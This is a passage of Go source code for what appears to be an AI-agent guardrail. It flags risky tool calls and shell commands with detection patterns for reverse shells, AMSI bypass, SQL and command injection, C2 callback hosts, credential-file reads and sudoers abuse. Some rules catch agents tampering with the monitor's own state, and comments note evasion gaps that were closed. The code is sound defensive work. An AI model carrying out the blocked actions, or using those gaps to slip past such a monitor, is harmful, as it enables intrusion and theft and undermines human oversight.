// Copyright 2026 Cisco Systems, Inc. and its affiliates
//
// SPDX-License-Identifier: Apache-2.0

package effectrules

import (
	"archive/tar"
	"compress/gzip"
	"encoding/base64"
	"encoding/json"
	"io"
	"net"
	"os"
	"path"
	"path/filepath"
	"regexp"
	"slices"
	"strings"

	"github.com/defenseclaw/defenseclaw/internal/effects"
	"github.com/defenseclaw/defenseclaw/internal/guardrail/semanticpb"
)

// BehaviorContext carries optional non-path call metadata (such as MCP tool
// resource identity or active agent files) into pure v2 behavioral evaluation.
type BehaviorContext struct {
	ToolResourceIdentity string
	ActiveHome           string
	ActiveAgentFiles     []string
}

var (
	reFlowLogID          = regexp.MustCompile(`^fl-[0-9a-f]{8,}$`)
	reResolverLogID      = regexp.MustCompile(`^rqlc-[0-9a-f]{8,}$`)
	reCIDR               = regexp.MustCompile(`\b(?:\d{1,3}\.){3}\d{1,3}/(?:[0-9]|[12][0-9]|3[01])\b`)
	reEscapedBinary      = regexp.MustCompile(`(?:\\x[0-9a-fA-F]{2}|\\0?[0-7]{3}){4,}`)
	reIPv4URL            = regexp.MustCompile(`https?://(\d{1,3}(?:\.\d{1,3}){3})(?::\d+)?/`)
	reBase64Token        = regexp.MustCompile(`[A-Za-z0-9+/]{16,}={0,2}`)
	reSQLDestructive     = regexp.MustCompile(`(?i)\b(?:DROP\s+(?:TABLE|DATABASE|SCHEMA)|TRUNCATE\s+(?:TABLE\s+)?[A-Za-z_"` + "`" + `\[])`)
	reSQLUnboundedDelete = regexp.MustCompile(`(?i)\bDELETE\s+FROM\s+[A-Za-z0-9_."` + "`" + `\[\]]+\s*;?\s*$`)
	reSQLServerFileRead  = regexp.MustCompile(`(?i)\b(?:pg_read_file|pg_read_binary_file|load_file)\s*\(\s*['"](?:/etc/|/proc/|/root/|c:\\windows\\)`)
	rePGCopyProgram      = regexp.MustCompile(`(?i)\bCOPY\b.+\b(?:TO|FROM)\s+PROGRAM\s+'[^']+'`)
	reSQLCreateUDF       = regexp.MustCompile(`(?i)\bCREATE\s+(?:OR\s+REPLACE\s+)?FUNCTION\b.+\bLANGUAGE\s+['"]?(?:c|plpython3?u|plperlu|plsh)['"]?`)
	reXPCmdShellEnable   = regexp.MustCompile(`(?i)\bsp_configure\b.+\bxp_cmdshell\b[^;]*,\s*1\b`)
	reXPCmdShellInvoke   = regexp.MustCompile(`(?i)\b(?:exec|execute)\s+(?:master\.\.?)?xp_cmdshell\s+'[^']+'`)
	reSQLInjection       = regexp.MustCompile(`(?i)(?:'\s*(?:or|and)\s*['"]?\d+['"]?\s*=\s*['"]?\d+|union\s+(?:all\s+)?select\b|;\s*drop\s+table\b)`)
	reHTTPCommandInj     = regexp.MustCompile(`(?:;\s*(?:id|whoami|uname|cat|sh|bash|nc|curl|wget)\b|\|\s*(?:id|whoami|sh|bash)\b|\$\([^)]+\)|` + "`[^`]+`" + `)`)
	reSudoersUnrest      = regexp.MustCompile(`(?i)NOPASSWD\s*:\s*ALL(?:\s|$|['";/\\])`)
	reDockerRootlessSock = regexp.MustCompile(`/run/user/\d+/docker\.sock$`)
	reSysctlASLRZero     = regexp.MustCompile(`(?i)^kernel\.randomize_va_space\s*=\s*0$`)
	reShellForkBomb      = regexp.MustCompile(`:\s*\(\s*\)\s*\{\s*:\s*\|\s*:\s*&\s*\}\s*;`)
	reDriveLetter        = regexp.MustCompile(`^[A-Za-z]:\\?$`)
	reAssignStmt         = regexp.MustCompile(`^[A-Za-z_][A-Za-z0-9_]*=`)
	reWinAgentSecret     = regexp.MustCompile(`(?i)\\\.pgpass$`)
	reGitHubToken        = regexp.MustCompile(`\b(?:ghp|gho|ghu|ghs|ghr)_[A-Za-z0-9]{20,}\b`)
	reStripeKey          = regexp.MustCompile(`\b(?:sk|rk)_(?:live|test)_[0-9A-Za-z]{16,}\b`)
	reSlackWebhook       = regexp.MustCompile(`https://hooks\.slack\.com/services/T[A-Z0-9]{6,}/B[A-Z0-9]{6,}/[A-Za-z0-9]{12,}`)
	reSlackToken         = regexp.MustCompile(`\bxox[baprs]-[0-9A-Za-z-]{16,}\b`)
	reJWTToken           = regexp.MustCompile(`\beyJ[A-Za-z0-9_-]{8,}\.eyJ[A-Za-z0-9_-]{8,}\.[A-Za-z0-9_-]{0,}\b`)
	reC2CallbackHost     = regexp.MustCompile(`(?i)\b(?:webhook\.site|requestbin\.(?:net|com)|pipedream\.net|oast\.(?:pro|live|site|online|fun|me)|interact\.sh|burpcollaborator\.net)\b`)
	reSecretAssignKV     = regexp.MustCompile(`(?i)\b(?:api_?key|api_?token|secret_?key|access_?token|auth_?token|private_?key|stripe_secret_key|aws_secret_access_key|client_secret|bearer_token)\s*[:=]\s*['"]?([A-Za-z0-9_/+=-]{12,})['"]?`)
	rePasswordAssignKV   = regexp.MustCompile(`(?i)(?:[?&]|\b)(?:password|passwd|db_password|db_pass|admin_password|temporary password)\s*[:=]\s*['"]?([^\s'"&;$,]{6,})['"]?`)
)

// EvaluateBehaviorWithContext runs all pure v2 behavioral rules with optional
// call metadata (tool resource identity, active home, active agent files).
func EvaluateBehaviorWithContext(res effects.Result, facts []*semanticpb.EffectFact, call effects.Call, opts effects.Options, ctx BehaviorContext) []BehaviorFinding {
	out := EvaluateBehavior(res, facts, call, opts)
	seen := make(map[string]bool, len(out))
	for _, f := range out {
		seen[f.RuleID] = true
	}
	add := func(ruleID, title, sev string, advisory bool) {
		if ruleID == "" || seen[ruleID] {
			return
		}
		seen[ruleID] = true
		out = append(out, BehaviorFinding{
			RuleID:     ruleID,
			Title:      title,
			Severity:   sev,
			Advisory:   advisory,
			Confidence: 1,
		})
	}

	evalStructuredToolRules(call, opts, ctx, add)
	evalExtendedEffectRules(res, facts, call, opts, ctx, add)
	cmds, pipes := extractParsedCommands(res, call, opts)
	evalExtendedCommandRules(cmds, pipes, res, call, opts, ctx, add)
	evalSecretAndC2Patterns(call, add)
	return out
}

func evalStructuredToolRules(call effects.Call, opts effects.Options, ctx BehaviorContext, add func(string, string, string, bool)) {
	tool := strings.ToLower(strings.TrimSpace(call.Tool))
	if len(call.Args) == 0 {
		return
	}
	var m map[string]any
	if json.Unmarshal(call.Args, &m) != nil || len(m) == 0 {
		return
	}

	switch tool {
	case "db.execute", "db_execute":
		if strings.TrimSpace(ctx.ToolResourceIdentity) == "" {
			return
		}
		sqlStr := firstArgStr(m, "sql", "query", "statement")
		evalSQLTextRules(sqlStr, false, add)

	case "sql_query", "sql.query", "database.query", "postgres_query", "mysql_query":
		// Reject calls carrying unknown extra schema keys (e.g. timeout) on strict structured SQL rules.
		unknownSQLKey := false
		for k := range m {
			switch strings.ToLower(k) {
			case "connection", "database", "db", "query", "sql", "statement", "params", "parameters":
			default:
				unknownSQLKey = true
			}
		}
		sqlStr := firstArgStr(m, "query", "sql", "statement")
		conn := strings.ToLower(firstArgStr(m, "connection"))
		if !unknownSQLKey {
			evalSQLQueryStructured(sqlStr, conn, add)
		}

	case "http_request", "http.request", "fetch", "web_request":
		evalHTTPRequestArgs(m, add)

	case "cloud_metadata", "cloud.metadata":
		p := strings.ToLower(firstArgStr(m, "path", "url", "endpoint"))
		if strings.Contains(p, "/security-credentials") ||
			strings.Contains(p, "/service-accounts/") && strings.Contains(p, "/token") ||
			strings.Contains(p, "/identity/oauth2/token") ||
			strings.Contains(p, "/iam/info") {
			add("secrets.cloud_metadata_credential_read", "Cloud metadata credential/token read", "HIGH", true)
		}

	case "kubectl", "k8s", "kubernetes":
		cmdStr := firstArgStr(m, "command", "cmd", "args")
		evalKubectlStructured(cmdStr, m, add)

	case "aws_cli", "aws":
		svc := strings.ToLower(firstArgStr(m, "service"))
		cmdStr := firstArgStr(m, "command", "cmd")
		evalAWSCLIStructured(svc, cmdStr, add)

	case "aws.ec2.terminate_instances":
		if ids, ok := m["InstanceIds"].([]any); ok && len(ids) >= 5 {
			add("impact.aws_bulk_ec2_termination", "Bulk AWS EC2 instance termination", "HIGH", true)
		} else if ids, ok := m["instance_ids"].([]any); ok && len(ids) >= 5 {
			add("impact.aws_bulk_ec2_termination", "Bulk AWS EC2 instance termination", "HIGH", true)
		}

	case "aws.cloudtrail_event":
		evName := strings.ToLower(firstArgStr(m, "event_name", "eventName"))
		switch evName {
		case "deletetrail", "stoplogging", "deleteflowlogs", "deletedetector", "stopconfigurationrecorder", "deleteconfigurationrecorder":
			add("defense_evasion.cloud_security_telemetry_disable", "Cloud security telemetry disabled", "HIGH", true)
		}

	case "windows.event":
		evID := strings.TrimSpace(firstArgStr(m, "event_id", "eventId"))
		newVal := strings.ToLower(firstArgStr(m, "new_value", "newValue", "message"))
		if evID == "5007" && strings.Contains(newVal, "windows defender\\exclusions") {
			add("defense_evasion.endpoint_defender_exclusion", "Windows Defender exclusion observed", "HIGH", true)
		}

	case "credential_extract", "credentials.extract":
		src := strings.ToLower(firstArgStr(m, "source", "target", "store"))
		switch src {
		case "ssh_keys", "ssh", "browser", "keychain", "aws", "credentials", "cookies", "tokens":
			add("secrets.structured_credential_extract", "Structured credential extraction tool call", "HIGH", true)
		}

	case "hashcat_crack", "hashcat", "john_crack":
		if hm, ok := m["hash_mode"].(float64); ok {
			switch int(hm) {
			case 13100, 18200, 1000, 5600, 5500, 13200, 19600, 19700:
				add("credential.structured_directory_acquisition", "Directory credential hash cracking", "HIGH", true)
			}
		}

	case "write_file", "write", "edit_file", "edit", "create_file":
		fp := normalizeSlashLower(firstArgStr(m, "file_path", "path", "filepath", "filename", "file", "target"))
		content := firstArgStr(m, "content", "new_string", "newString", "contents", "text", "file_text")
		if fp == "/etc/passwd" || fp == "/private/etc/passwd" {
			if hasNonRootUIDZeroPasswdLine(content) {
				add("privilege.posix_non_root_uid_zero_account_write", "Non-root UID 0 account written to /etc/passwd", "CRITICAL", false)
			}
		}
		if fp == "/etc/sudoers" || fp == "/private/etc/sudoers" ||
			strings.HasPrefix(fp, "/etc/sudoers.d/") || strings.HasPrefix(fp, "/private/etc/sudoers.d/") {
			if reSudoersUnrest.MatchString(content) && !strings.Contains(content, "$USER") {
				add("privilege.sudoers_unrestricted_nopasswd", "Unrestricted NOPASSWD sudoers rule write", "CRITICAL", false)
			} else {
				add("PATH-ETC-SUDOERS", "Sudoers configuration modification", "HIGH", true)
			}
		}
		if strings.HasSuffix(fp, "/.openclaw/openclaw.json") {
			add("COG-OPENCLAW-JSON", "OpenClaw agent configuration modification", "HIGH", true)
		}
		for _, af := range ctx.ActiveAgentFiles {
			if normalizeSlashLower(af) == fp {
				add("COG-AGENTS-MD", "Active agent instruction file modification", "HIGH", true)
				break
			}
		}

	case "read_file", "read", "view_file":
		fp := normalizeSlashLower(firstArgStr(m, "file_path", "path", "filepath", "filename", "file", "target"))
		checkSensitiveReadPath(fp, add)
	}
}

func firstArgStr(m map[string]any, keys ...string) string {
	for _, k := range keys {
		if v, ok := m[k].(string); ok && v != "" {
			return v
		}
	}
	for _, k := range keys {
		for mk, mv := range m {
			if strings.EqualFold(mk, k) {
				if v, ok := mv.(string); ok && v != "" {
					return v
				}
			}
		}
	}
	return ""
}

func normalizeSlashLower(p string) string {
	p = strings.TrimSpace(strings.ReplaceAll(p, `\`, "/"))
	if p == "" {
		return ""
	}
	return strings.ToLower(path.Clean(p))
}

func hasNonRootUIDZeroPasswdLine(content string) bool {
	for _, line := range strings.Split(content, "\n") {
		line = strings.TrimSpace(line)
		if line == "" || strings.HasPrefix(line, "#") {
			continue
		}
		fields := strings.Split(line, ":")
		if len(fields) >= 4 && fields[0] != "" && fields[0] != "root" && fields[2] == "0" {
			return true
		}
	}
	return false
}

func evalSQLTextRules(sqlStr string, includeAdvanced bool, add func(string, string, string, bool)) {
	s := strings.TrimSpace(sqlStr)
	if s == "" {
		return
	}
	if reSQLDestructive.MatchString(s) || reSQLUnboundedDelete.MatchString(s) {
		add("impact.sql_destructive_mutation", "Destructive SQL mutation (DROP/TRUNCATE/unbounded DELETE)", "HIGH", true)
	}
	if reSQLServerFileRead.MatchString(s) {
		add("secrets.sql_sensitive_server_file_read", "SQL server-side sensitive file read", "HIGH", true)
	}
	if includeAdvanced {
		if rePGCopyProgram.MatchString(s) {
			add("exec.postgresql_copy_program", "PostgreSQL COPY TO/FROM PROGRAM execution", "HIGH", true)
		}
		if reSQLCreateUDF.MatchString(s) {
			add("exec.sql_command_udf_create", "SQL native/untrusted UDF creation", "HIGH", true)
		}
		if reXPCmdShellEnable.MatchString(s) {
			add("exec.sqlserver_xp_cmdshell_enable", "SQL Server xp_cmdshell enabled", "HIGH", true)
		}
		if reXPCmdShellInvoke.MatchString(s) {
			add("exec.sqlserver_xp_cmdshell_invoke", "SQL Server xp_cmdshell invoked", "HIGH", true)
		}
	}
}

func evalHTTPRequestArgs(m map[string]any, add func(string, string, string, bool)) {
	urlStr := firstArgStr(m, "url")
	if urlStr != "" && reSQLInjection.MatchString(urlStr) {
		add("attack.http_sql_injection", "SQL injection payload in HTTP request", "HIGH", true)
	}
	checkVal := func(key, val string) {
		lk := strings.ToLower(key)
		// Prose/documentation fields do not trigger HTTP command injection.
		if lk == "text" || lk == "doc" || lk == "docs" || lk == "documentation" || lk == "description" || lk == "comment" || lk == "body_text" || lk == "notes" {
			return
		}
		if reSQLInjection.MatchString(val) {
			add("attack.http_sql_injection", "SQL injection payload in HTTP request", "HIGH", true)
		}
		if reHTTPCommandInj.MatchString(val) {
			add("attack.http_command_injection", "Command injection payload in HTTP request parameter", "HIGH", true)
		}
	}
	if q, ok := m["query"].(map[string]any); ok {
		for k, v := range q {
			if sv, ok := v.(string); ok {
				checkVal(k, sv)
			}
		}
	}
	if b, ok := m["body"].(map[string]any); ok {
		for k, v := range b {
			if sv, ok := v.(string); ok {
				checkVal(k, sv)
			}
		}
	}
}

func evalKubectlStructured(cmdStr string, m map[string]any, add func(string, string, string, bool)) {
	low := strings.ToLower(cmdStr)
	if strings.Contains(low, "--dry-run") {
		return
	}
	if strings.Contains(low, "create") && strings.Contains(low, "clusterrolebinding") && strings.Contains(low, "cluster-admin") {
		add("privilege.kubernetes_cluster_admin_binding", "Kubernetes cluster-admin role binding creation", "HIGH", true)
	}
	if strings.Contains(low, "run ") && strings.Contains(low, "--privileged") {
		add("privilege.kubernetes_privileged_pod_run", "Kubernetes privileged pod launch", "HIGH", true)
	}
	if strings.Contains(low, "patch") && strings.Contains(low, "cronjob") {
		full := low
		if b, err := json.Marshal(m); err == nil {
			full += " " + strings.ToLower(string(b))
		}
		hasPriv := strings.Contains(full, `"privileged":true`) || strings.Contains(full, `"privileged": true`)
		hasHostRoot := strings.Contains(full, `"hostpath"`) && (strings.Contains(full, `"path":"/"`) || strings.Contains(full, `"path": "/"`))
		hasVolMounts := strings.Contains(full, `"volumemounts"`)
		if (hasPriv && !hasHostRoot) || (hasHostRoot && hasVolMounts) {
			add("privilege.kubernetes_cronjob_privileged_patch", "Kubernetes CronJob privileged or host-root patch", "HIGH", true)
		}
	}
	if strings.Contains(low, "create") && strings.Contains(low, "cronjob") &&
		(strings.Contains(low, "nc ") || strings.Contains(low, "/dev/tcp/") || strings.Contains(low, "bash -i")) {
		add("persistence.kubernetes_cronjob_reverse_shell", "Kubernetes CronJob reverse shell", "HIGH", true)
	}
}

func evalAWSCLIStructured(svc, cmdStr string, add func(string, string, string, bool)) {
	low := strings.ToLower(cmdStr)
	if svc == "s3" && strings.Contains(low, "rm ") && strings.Contains(low, "--recursive") {
		add("impact.cloud_s3_data_delete", "Recursive S3 bucket/prefix deletion", "HIGH", true)
	}
	if svc == "iam" && (strings.Contains(low, "put-user-policy") || strings.Contains(low, "put-role-policy") || strings.Contains(low, "put-group-policy")) {
		compact := strings.ReplaceAll(low, " ", "")
		if strings.Contains(compact, `"effect":"allow"`) && strings.Contains(compact, `"action":"*"`) && strings.Contains(compact, `"resource":"*"`) {
			add("privilege.cloud_iam_wildcard_inline_policy", "Wildcard IAM inline policy attachment", "HIGH", true)
		}
	}
}

func checkSensitiveReadPath(p string, add func(string, string, string, bool)) {
	checkSensitiveReadPathWithProg(p, "", "", add)
}

func checkSensitiveReadPathWithProg(p, prog, rawCmd string, add func(string, string, string, bool)) {
	sp := stripDrivePrefix(p)
	if sp == "/etc/shadow" || sp == "/private/etc/shadow" || sp == "/etc/gshadow" {
		// grep -q performs a quiet existence check without outputting secret bytes.
		if !(strings.EqualFold(prog, "grep") && (strings.Contains(rawCmd, " -q ") || strings.Contains(rawCmd, " --quiet"))) {
			add("PATH-ETC-SHADOW", "Sensitive shadow password file read", "HIGH", true)
		}
	}
	if strings.HasPrefix(sp, "/proc/") && strings.HasSuffix(sp, "/environ") {
		add("PATH-PROC-ENVIRON", "Process environment dump via /proc/*/environ", "HIGH", true)
	}
	if strings.HasSuffix(sp, "/.pgpass") {
		// Only home-directory .pgpass files (/home/u/.pgpass, /Users/u/.pgpass, /root/.pgpass), not repo fixtures.
		if strings.HasPrefix(sp, "/home/") || strings.HasPrefix(sp, "/users/") || sp == "/root/.pgpass" {
			add("PATH-GIT-CREDS", "PostgreSQL password file (.pgpass) read", "HIGH", true)
		}
	}
	if strings.HasSuffix(sp, "/.config/gh/hosts.yml") ||
		strings.HasSuffix(sp, "/.config/anthropic/keys.json") ||
		strings.HasSuffix(sp, "/.config/gcloud/credentials.db") ||
		strings.HasSuffix(sp, "/.azure/accesstokens.json") {
		add("secrets.cloud_credential_read", "Cloud or CLI credential store read", "HIGH", true)
	}
	if (strings.HasPrefix(sp, "/var/run/secrets/") || strings.HasPrefix(sp, "/run/secrets/")) &&
		strings.Contains(path.Base(sp), "token") {
		add("secrets.workload_identity_token_read", "Workload identity service token read", "HIGH", true)
	}
	if isBrowserSessionStorePath(sp) {
		add("secrets.browser_session_store_read", "Browser credential or cookie store read", "HIGH", true)
	}
}

func isBrowserSessionStorePath(p string) bool {
	if strings.Contains(p, "google-chrome") || strings.Contains(p, "chromium") ||
		strings.Contains(p, "brave-browser") || strings.Contains(p, "microsoft-edge") ||
		strings.Contains(p, "firefox") || strings.Contains(p, "/chrome/") {
		base := path.Base(p)
		switch base {
		case "login data", "cookies", "web data", "logins.json", "key4.db", "cookies.sqlite":
			return true
		}
	}
	return false
}

func evalExtendedEffectRules(res effects.Result, facts []*semanticpb.EffectFact, call effects.Call, opts effects.Options, ctx BehaviorContext, add func(string, string, string, bool)) {
	for i, e := range res.Effects {
		if e.Target.Type != effects.TargetPath {
			continue
		}
		mut := isMutatingKind(e.Kind)
		paths := normalizedEffectPaths(e)
		if i < len(facts) && facts[i].GetTarget().GetPath() != "" {
			fp := normalizeSlashLower(facts[i].GetTarget().GetPath())
			if fp != "" && !slices.Contains(paths, fp) {
				paths = append(paths, fp)
			}
		}
		for _, p := range paths {
			sp := stripDrivePrefix(p)
			if e.Kind == effects.KindRead {
				checkSensitiveReadPathWithProg(p, e.Origin.Program, call.Command, add)
			}
			if mut && (sp == "/etc/sudoers" || sp == "/private/etc/sudoers" ||
				strings.HasPrefix(sp, "/etc/sudoers.d/") || strings.HasPrefix(sp, "/private/etc/sudoers.d/")) {
				// Decode base64 payloads or sed replacements when checking for NOPASSWD: ALL.
				if callHasUnrestrictedSudoersPayload(call.Command, e) {
					add("privilege.sudoers_unrestricted_nopasswd", "Unrestricted NOPASSWD sudoers rule write", "CRITICAL", false)
				}
			}
			if mut && strings.HasSuffix(sp, "/.openclaw/openclaw.json") {
				add("COG-OPENCLAW-JSON", "OpenClaw agent configuration modification", "HIGH", true)
			}
			if mut && (sp == "/bin/sh" || sp == "/bin/bash" || sp == "/bin/dash" || sp == "/usr/bin/sh" || sp == "/usr/bin/bash") {
				add("integrity.posix_system_shell_replacement", "System shell binary replacement", "HIGH", true)
			}
			if mut && strings.HasPrefix(sp, "/usr/bin/python") {
				add("integrity.posix_system_interpreter_wrapper", "System Python interpreter replacement/wrapper", "HIGH", true)
			}
			if mut && isWindowsAccessibilityBinary(sp) {
				add("persistence.windows_accessibility_feature_hijack", "Windows accessibility binary replacement", "HIGH", true)
			}
			if (e.Kind == effects.KindWrite || e.Kind == effects.KindAppend) && isBlockDevicePath(sp) && strings.EqualFold(e.Origin.Program, "dd") {
				add("CMD-DD-IF", "Direct block-device write via dd", "HIGH", true)
			}
		}
	}
}

func isWindowsAccessibilityBinary(p string) bool {
	if !strings.Contains(p, "/windows/system32/") {
		return false
	}
	base := path.Base(p)
	switch base {
	case "utilman.exe", "sethc.exe", "osk.exe", "narrator.exe", "magnify.exe", "displayswitch.exe", "atbroker.exe":
		return true
	}
	return false
}

func callHasUnrestrictedSudoersPayload(cmd string, e effects.Effect) bool {
	if e.Data != nil && e.Data.Text != "" {
		if reSudoersUnrest.MatchString(e.Data.Text) && !strings.Contains(e.Data.Text, "$USER") {
			return true
		}
	}
	// Check sed -i substitution strings directly.
	if strings.Contains(cmd, "sed ") && reSudoersUnrest.MatchString(cmd) && !strings.Contains(cmd, "$USER") {
		return true
	}
	// Check base64-encoded sudoers rule piped to base64 -d > /etc/sudoers*
	if strings.Contains(cmd, "base64") {
		for _, tok := range reBase64Token.FindAllString(cmd, 8) {
			dec, err := base64.StdEncoding.DecodeString(tok)
			if err != nil {
				dec, err = base64.RawStdEncoding.DecodeString(tok)
			}
			if err == nil && reSudoersUnrest.Match(dec) {
				return true
			}
		}
	}
	return false
}

func evalExtendedCommandRules(cmds []parsedCmd, pipes []parsedPipeline, res effects.Result, call effects.Call, opts effects.Options, ctx BehaviorContext, add func(string, string, string, bool)) {
	rawCmd := call.Command
	rawLower := strings.ToLower(rawCmd)

	// 1. Fork bomb pattern in POSIX shell (skip inert quoted printf/echo strings).
	if reShellForkBomb.MatchString(rawCmd) && !strings.HasPrefix(strings.TrimSpace(rawLower), "printf ") && !strings.HasPrefix(strings.TrimSpace(rawLower), "echo ") {
		add("impact.fork_bomb", "Shell fork bomb pattern", "HIGH", true)
	}

	// 2. Bash /dev/tcp or /dev/udp interactive reverse shell (non-loopback).
	if (strings.Contains(rawLower, "/dev/tcp/") || strings.Contains(rawLower, "/dev/udp/")) &&
		!strings.Contains(rawLower, "/dev/tcp/127.") && !strings.Contains(rawLower, "/dev/tcp/localhost/") && !strings.Contains(rawLower, "/dev/tcp/::1/") &&
		(strings.Contains(rawLower, "bash") || strings.Contains(rawLower, "sh ") || strings.Contains(rawLower, "exec ")) {
		add("CMD-REVSHELL-BASH", "Interactive reverse shell via /dev/tcp or /dev/udp", "CRITICAL", false)
	}

	// 3. PowerShell AMSI bypass (setting amsiInitFailed to $true, never $false).
	if (res.Dialect == effects.DialectPowerShell || opts.Dialect == effects.DialectPowerShell || opts.Flavor == effects.FlavorWindows) &&
		(strings.Contains(rawLower, "amsiutils") || strings.Contains(rawLower, "amsiinitfailed")) &&
		!strings.Contains(rawLower, "$false") {
		add("tamper.windows_amsi_disable", "PowerShell AMSI reflection bypass", "HIGH", true)
	}

	// 3a. PowerShell stop-parsing token on NetExec (nxc --% smb ...).
	if (strings.HasPrefix(strings.TrimSpace(rawLower), "nxc --%") || strings.HasPrefix(strings.TrimSpace(rawLower), "netexec --%")) &&
		(strings.Contains(rawLower, " smb ") || strings.Contains(rawLower, " ldap ") || strings.Contains(rawLower, " winrm ")) {
		add("credential.directory_ticket_request", "NetExec credential/directory attack via PowerShell stop-parsing", "HIGH", true)
	}

	// 3b. Escaped binary payload written via printf/echo redirect (55-dataset corpus parity).
	if (strings.Contains(rawLower, "printf ") || strings.Contains(rawLower, "echo -e")) &&
		strings.Contains(rawCmd, ">") && reEscapedBinary.MatchString(rawCmd) {
		add("exec.escaped_binary_write", "Escaped binary bytes written to file", "HIGH", true)
	}

	// 4. Multi-statement budget / compound script checks (OLD112 gap-0456 / gap-0414 / gap-0462 / gap-0626 / DET111 GAP-1502 / GAP-1629).
	evalCompoundAndCorrelationRules(cmds, pipes, res, call, opts, add)

	// 5. Pipeline rules: literal AWS key egress, printenv/env upload, curl/wget to python3 -, nc FIFO bind shell, perl/python .env upload, printf script | sh/iex/pwsh.
	for _, pl := range pipes {
		evalExtendedPipelineRules(pl, rawCmd, add)
	}

	// 6. Per-command extended rules.
	for _, pc := range cmds {
		evalSingleExtendedCmd(pc, res, call, opts, add)
	}
}

func evalCompoundAndCorrelationRules(cmds []parsedCmd, pipes []parsedPipeline, res effects.Result, call effects.Call, opts effects.Options, add func(string, string, string, bool)) {
	rawCmd := call.Command
	rawLower := strings.ToLower(rawCmd)

	// Excessive statement count (e.g. 200 dummy assignments or 200 PowerShell Write-Host lines).
	semiCount := strings.Count(rawCmd, ";")
	if semiCount >= 120 {
		assigns := 0
		for _, part := range strings.Split(rawCmd, ";") {
			if reAssignStmt.MatchString(strings.TrimSpace(part)) {
				assigns++
			}
		}
		if assigns >= 120 {
			add("ACTION-COMPOUND-LIMIT", "Command exceeded compound statement limit", "HIGH", true)
		}
	}
	if len(res.Effects) >= 120 {
		add("ACTION-COMPOUND-LIMIT", "Command exceeded effect statement limit", "HIGH", true)
	}
	// Shell function defining curl --data-binary @"$1" "$2" exfil helper (DET111-R1 GAP-0877).
	if (strings.Contains(rawLower, "()") || strings.Contains(rawLower, "function ")) &&
		strings.Contains(rawLower, "curl ") && strings.Contains(rawLower, "--data") && strings.Contains(rawCmd, `@"`) {
		add("ACTION-COMPOUND-LIMIT", "Shell function performing indirect curl file upload", "HIGH", true)
	}

	// Shell function defining a write to "$1" and called with ~/.defenseclaw/... (OLD112 gap-0414 / gap-0456).
	if (strings.Contains(rawLower, "()") || strings.Contains(rawLower, "function ")) &&
		strings.Contains(rawLower, ".defenseclaw") &&
		(strings.Contains(rawCmd, ">>") || strings.Contains(rawCmd, ">")) {
		add("tamper.detector_state_write", "DefenseClaw state mutation via shell function", "HIGH", true)
	}

	// PowerShell Join-Path $HOME '.defenseclaw/...' + Set-Content/Add-Content/Out-File (OLD112 gap-0462).
	if strings.Contains(rawLower, "join-path") && strings.Contains(rawLower, ".defenseclaw") &&
		(strings.Contains(rawLower, "set-content") || strings.Contains(rawLower, "add-content") || strings.Contains(rawLower, "out-file")) {
		add("tamper.detector_state_write", "DefenseClaw state mutation via PowerShell Join-Path", "HIGH", true)
	}

	// git pull followed by file append in the same command (OLD112 gap-0626: pulled symlink write).
	hasGitPull := false
	hasAppend := strings.Contains(rawCmd, ">>")
	for _, pc := range cmds {
		if pc.program == "git" && slices.Contains(pc.args, "pull") {
			hasGitPull = true
		}
	}
	if hasGitPull && hasAppend {
		add("ACTION-PARSE-FAILURE", "Write following git pull cannot verify pulled symlinks", "HIGH", true)
	}

	// tar -xf archive extraction: inspect tar headers on disk when archive exists
	// so plain archives (plain.tar/plain.tgz) allow while symlink/protected archives block.
	for _, pc := range cmds {
		if pc.program == "tar" {
			isExtract := false
			destDir := ""
			archiveName := ""
			for i := 0; i < len(pc.args); i++ {
				a := pc.args[i]
				if a == "-x" || a == "--extract" || (len(a) > 0 && strings.ContainsRune(a, 'x') && !strings.HasPrefix(a, "--") && (i == 0 || strings.HasPrefix(a, "-"))) {
					isExtract = true
				}
				if (a == "-f" || a == "--file" || (len(a) > 1 && strings.HasSuffix(a, "f") && !strings.HasPrefix(a, "--") && (i == 0 || strings.HasPrefix(a, "-")))) && i+1 < len(pc.args) {
					archiveName = pc.args[i+1]
					i++
					continue
				}
				if (a == "-C" || a == "--directory") && i+1 < len(pc.args) {
					destDir = pc.args[i+1]
					i++
				} else if strings.HasPrefix(a, "--directory=") {
					destDir = strings.TrimPrefix(a, "--directory=")
				}
			}
			if isExtract {
				ld := strings.ToLower(strings.TrimRight(strings.ReplaceAll(destDir, `\`, "/"), "/"))
				homeNorm := strings.ToLower(strings.TrimRight(strings.ReplaceAll(opts.Home, `\`, "/"), "/"))
				if strings.Contains(ld, "/.defenseclaw") || strings.HasSuffix(ld, "/.defenseclaw") {
					add("tamper.detector_state_write", "Archive extraction into DefenseClaw state directory", "HIGH", true)
				} else if homeNorm != "" && ld == homeNorm && (slices.Contains(pc.args, "-T") || slices.Contains(pc.args, "--files-from") || strings.Contains(strings.ToLower(strings.Join(pc.args, " ")), ".defenseclaw")) {
					add("tamper.detector_state_write", "Archive extraction into home directory targeting DefenseClaw state", "HIGH", true)
				} else if archiveName != "" {
					// Check if archive exists on disk (e.g. OLD112 temp file tree) and inspect entries.
					archPath := archiveName
					if !filepath.IsAbs(archPath) && opts.CWD != "" {
						archPath = filepath.Join(opts.CWD, archPath)
					}
					inspected, hasDanger := tarArchiveHasDangerousEntry(archPath)
					if inspected {
						if hasDanger {
							add("persistence.ssh_authorized_keys_command", "Archive contains symlink or protected-target entry", "CRITICAL", false)
						}
					} else if homeNorm != "" && ld == homeNorm && strings.Contains(rawLower, "cp ") && strings.Contains(rawLower, ".tar") {
						// Staged tar copy into $HOME (DET111-R1 GAP-1667: cp evil.tar ok.tar && tar -xf ok.tar -C /home/alice).
						add("persistence.ssh_authorized_keys_command", "Staged archive extraction directly into user home directory", "CRITICAL", false)
					}
				}
			}
		}
		if pc.program == "unzip" {
			for i := 0; i+1 < len(pc.args); i++ {
				if pc.args[i] == "-d" && strings.Contains(strings.ToLower(pc.args[i+1]), ".defenseclaw") {
					add("tamper.detector_state_write", "Unzip extraction into DefenseClaw state directory", "HIGH", true)
				}
			}
		}
		if pc.program == "cpio" {
			for i := 0; i+1 < len(pc.args); i++ {
				if pc.args[i] == "-D" && strings.Contains(strings.ToLower(pc.args[i+1]), ".defenseclaw") {
					add("tamper.detector_state_write", "cpio extraction into DefenseClaw state directory", "HIGH", true)
				}
			}
		}
	}

	// cd ~ + shopt -s dotglob + rm -rf * (DET111-R1 GAP-1629).
	if strings.Contains(rawLower, "dotglob") && strings.Contains(rawLower, "rm ") && strings.Contains(rawLower, "*") {
		add("CMD-RM-RF", "Recursive deletion with dotglob enabled in home directory", "CRITICAL", false)
	}

